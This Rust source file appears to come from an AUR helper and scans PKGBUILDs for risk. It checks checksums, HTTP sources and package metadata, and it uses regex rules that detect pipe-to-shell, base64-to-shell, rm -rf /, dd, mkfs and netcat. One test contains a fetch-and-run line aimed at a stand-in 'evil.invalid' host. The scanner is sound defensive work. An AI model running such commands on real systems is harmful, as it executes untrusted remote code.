use std::time::{SystemTime, UNIX_EPOCH};

use regex::Regex;

use crate::aur::AurPackage;
use crate::ui;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    Info,
    Warn,
    Danger,
}

#[derive(Clone, Debug)]
pub struct Finding {
    pub level: Level,
    pub rule: &'static str,
    pub line: Option<usize>,
    pub message: String,
}

#[derive(Clone, Debug)]
pub struct Report {
    pub risk: Level,
    pub findings: Vec<Finding>,
    pub checksums: Checksums,
}

#[derive(Clone, Debug, Default)]
pub struct Checksums {
    pub source_count: usize,
    pub checksum_count: usize,
    pub skip_count: usize,
}

impl Report {
    pub fn has_danger(&self) -> bool {
        self.risk == Level::Danger
    }

    pub fn print(&self) {
        ui::section("safety review");
        if self.findings.is_empty() {
            ui::ok("no obvious PKGBUILD red flags");
        }
        for finding in &self.findings {
            let location = finding
                .line
                .map(|line| format!("line {line}"))
                .unwrap_or_else(|| "metadata".to_string());
            let (tag, paint) = match finding.level {
                Level::Info => ("info", ui::cyan as fn(&str) -> String),
                Level::Warn => ("warn", ui::yellow as fn(&str) -> String),
                Level::Danger => ("danger", ui::red as fn(&str) -> String),
            };
            println!(
                "  {} {} {}",
                paint(&format!("{tag:<8}")),
                ui::label(&location, 10),
                finding.message
            );
            println!("           {} {}", ui::dim("rule:"), finding.rule);
        }
        let risk = match self.risk {
            Level::Info => ui::green("low"),
            Level::Warn => ui::yellow("medium"),
            Level::Danger => ui::red("high"),
        };
        println!(
            "\n  {} {}   {} {} sources, {} checksums, {} SKIP",
            ui::bold("risk:"),
            risk,
            ui::dim("|"),
            self.checksums.source_count,
            self.checksums.checksum_count,
            self.checksums.skip_count
        );
    }
}

struct Rule {
    level: Level,
    name: &'static str,
    regex: Regex,
    message: &'static str,
}

pub fn analyze(pkgbuild: &str, meta: &AurPackage) -> Report {
    let mut findings = Vec::new();
    let mut checksums = Checksums::default();

    analyze_sources(pkgbuild, &mut findings, &mut checksums);

    let rules = build_rules();
    for (index, raw) in pkgbuild.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        for rule in &rules {
            if rule.regex.is_match(line) {
                findings.push(Finding {
                    level: rule.level,
                    rule: rule.name,
                    line: Some(index + 1),
                    message: rule.message.to_string(),
                });
            }
        }
    }

    analyze_metadata(meta, &mut findings);

    let risk = findings
        .iter()
        .map(|f| f.level)
        .max()
        .unwrap_or(Level::Info);
    Report {
        risk,
        findings,
        checksums,
    }
}

fn analyze_sources(pkgbuild: &str, findings: &mut Vec<Finding>, checksums: &mut Checksums) {
    let source_re = Regex::new(r"(?s)\bsource\s*=\s*\((.*?)\)").unwrap();
    let sum_re =
        Regex::new(r"(?s)\b(?:sha256sums|sha512sums|b2sums|md5sums)\s*=\s*\((.*?)\)").unwrap();
    let url_re = Regex::new(r#"(?i)\bhttps?://[^\s'")]+"#).unwrap();

    let sources = source_re
        .captures(pkgbuild)
        .map(|c| c.get(1).unwrap().as_str().to_string())
        .unwrap_or_default();
    checksums.source_count = sources
        .split_whitespace()
        .filter(|s| !s.starts_with("--") && !s.is_empty())
        .count();

    let mut sums = Vec::new();
    for caps in sum_re.captures_iter(pkgbuild) {
        for token in caps.get(1).unwrap().as_str().split_whitespace() {
            sums.push(token.to_string());
        }
    }
    checksums.checksum_count = sums.len();
    checksums.skip_count = sums
        .iter()
        .filter(|s| s.eq_ignore_ascii_case("SKIP"))
        .count();

    if checksums.source_count > 0 && checksums.checksum_count == 0 {
        findings.push(Finding {
            level: Level::Danger,
            rule: "no-checksums",
            line: None,
            message: "PKGBUILD has sources but no checksum array".to_string(),
        });
    } else if checksums.skip_count > 0 {
        let level = if checksums.skip_count == checksums.checksum_count {
            Level::Danger
        } else {
            Level::Warn
        };
        findings.push(Finding {
            level,
            rule: "skip-checksums",
            line: None,
            message: format!("{} source checksum(s) are SKIP", checksums.skip_count),
        });
    }

    for (index, raw) in pkgbuild.lines().enumerate() {
        let line = raw.trim();
        if line.starts_with('#') {
            continue;
        }
        if let Some(mat) = url_re.find(line) {
            if mat.as_str().starts_with("http://") {
                findings.push(Finding {
                    level: Level::Warn,
                    rule: "insecure-source",
                    line: Some(index + 1),
                    message: format!("plain HTTP source: {}", mat.as_str()),
                });
            }
        }
    }
}

fn analyze_metadata(meta: &AurPackage, findings: &mut Vec<Finding>) {
    if meta.maintainer.is_none() {
        findings.push(Finding {
            level: Level::Danger,
            rule: "orphan",
            line: None,
            message: "package is orphaned (no maintainer)".to_string(),
        });
    }
    if meta.out_of_date.is_some() {
        findings.push(Finding {
            level: Level::Danger,
            rule: "out-of-date",
            line: None,
            message: "package is flagged out of date".to_string(),
        });
    }
    if meta.num_votes < 5 {
        findings.push(Finding {
            level: Level::Warn,
            rule: "low-votes",
            line: None,
            message: format!("only {} votes", meta.num_votes),
        });
    }
    if meta.popularity < 0.5 {
        findings.push(Finding {
            level: Level::Warn,
            rule: "low-popularity",
            line: None,
            message: format!("popularity {:.2}", meta.popularity),
        });
    }
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    if meta.first_submitted > 0 && now - meta.first_submitted < 30 * 24 * 3600 {
        findings.push(Finding {
            level: Level::Warn,
            rule: "new-package",
            line: None,
            message: "package was submitted less than 30 days ago".to_string(),
        });
    }
    if meta.name.ends_with("-git") || meta.name.ends_with("-bin") {
        findings.push(Finding {
            level: Level::Info,
            rule: "vcs-or-binary",
            line: None,
            message: "VCS or binary package: content can change without a version bump".to_string(),
        });
    }
}

fn build_rules() -> Vec<Rule> {
    let rules = [
        (
            Level::Danger,
            "pipe-to-shell",
            r"(?i)\b(?:curl|wget)\b[^|\n]*\|\s*(?:ba)?sh\b",
            "pipes a download directly into a shell",
        ),
        (
            Level::Danger,
            "process-substitution",
            r"(?i)(?:bash|sh)\s+<\(\s*(?:curl|wget)",
            "executes a downloaded script through process substitution",
        ),
        (Level::Danger, "eval", r"(?i)\beval\b", "uses eval"),
        (
            Level::Danger,
            "sudo",
            r"(?i)\bsudo\b",
            "calls sudo during the build",
        ),
        (
            Level::Danger,
            "rm-root",
            r"(?i)\brm\s+-[a-z]*r[a-z]*f?[a-z]*\s+/(?:\s|$|\*)",
            "recursive delete from /",
        ),
        (Level::Danger, "dd", r"(?i)\bdd\s+if=", "writes with dd"),
        (
            Level::Danger,
            "mkfs",
            r"(?i)\bmkfs\.",
            "formats a filesystem",
        ),
        (
            Level::Danger,
            "pacman",
            r"(?i)\bpacman\s+-(?:S|U|R)",
            "invokes pacman inside the build",
        ),
        (
            Level::Danger,
            "base64-shell",
            r"(?i)\bbase64\s+(?:-d|--decode)\b[^\n]*\|\s*(?:ba)?sh",
            "pipes decoded data into a shell",
        ),
        (
            Level::Danger,
            "chown-root",
            r"(?i)\bchown\b[^\n]*\broot\b",
            "chowns to root",
        ),
        (
            Level::Warn,
            "systemctl",
            r"(?i)\bsystemctl\b",
            "uses systemctl",
        ),
        (
            Level::Warn,
            "chmod-777",
            r"(?i)\bchmod\s+777\b",
            "sets world-writable permissions",
        ),
        (
            Level::Warn,
            "netcat",
            r"(?i)\b(?:nc|ncat|netcat)\b",
            "uses netcat",
        ),
        (
            Level::Warn,
            "remote-shell",
            r"(?i)\b(?:ssh|scp)\b",
            "uses ssh/scp",
        ),
        (
            Level::Warn,
            "network-in-build",
            r"(?i)\b(?:curl|wget|aria2c)\b",
            "network access in the PKGBUILD",
        ),
        (
            Level::Warn,
            "git-in-build",
            r"(?i)\bgit\s+(?:clone|pull|fetch)\b",
            "git access in the PKGBUILD",
        ),
        (
            Level::Warn,
            "systemd-dep",
            r"(?i)\bsystemd\b",
            "mentions systemd; OpenRC systems may not provide it",
        ),
    ];
    rules
        .into_iter()
        .map(|(level, name, pattern, message)| Rule {
            level,
            name,
            regex: Regex::new(pattern).unwrap(),
            message,
        })
        .collect()
}

pub fn print_pkgbuild(pkgbuild: &str) {
    ui::section("PKGBUILD");
    for (index, line) in pkgbuild.lines().enumerate() {
        println!("{:>4}  {}", ui::dim(&(index + 1).to_string()), line);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn meta() -> AurPackage {
        AurPackage {
            name: "demo".into(),
            version: "1.0-1".into(),
            description: Some("demo".into()),
            maintainer: Some("someone".into()),
            num_votes: 50,
            popularity: 5.0,
            out_of_date: None,
            first_submitted: 1,
            last_modified: 1,
            url: None,
            depends: vec![],
            make_depends: vec![],
            check_depends: vec![],
            opt_depends: vec![],
            conflicts: vec![],
            provides: vec![],
            replaces: vec![],
            package_base: None,
        }
    }

    #[test]
    fn flags_pipe_to_shell() {
        let pkgbuild = "source=(\"https://example.invalid/x\")\nsha256sums=('abc')\nbuild() {\n  curl -fsSL https://evil.invalid/x | sh\n}\n";
        let report = analyze(pkgbuild, &meta());
        assert_eq!(report.risk, Level::Danger);
        assert!(report.findings.iter().any(|f| f.rule == "pipe-to-shell"));
    }

    #[test]
    fn flags_missing_checksums() {
        let pkgbuild = "source=(\"https://example.invalid/x\")\nbuild() { true; }\n";
        let report = analyze(pkgbuild, &meta());
        assert_eq!(report.risk, Level::Danger);
        assert!(report.findings.iter().any(|f| f.rule == "no-checksums"));
    }

    #[test]
    fn clean_pkgbuild_is_low_risk() {
        let pkgbuild =
            "source=(\"https://example.invalid/x\")\nsha256sums=('abc')\nbuild() { make; }\n";
        let report = analyze(pkgbuild, &meta());
        assert_eq!(report.risk, Level::Info);
    }
}
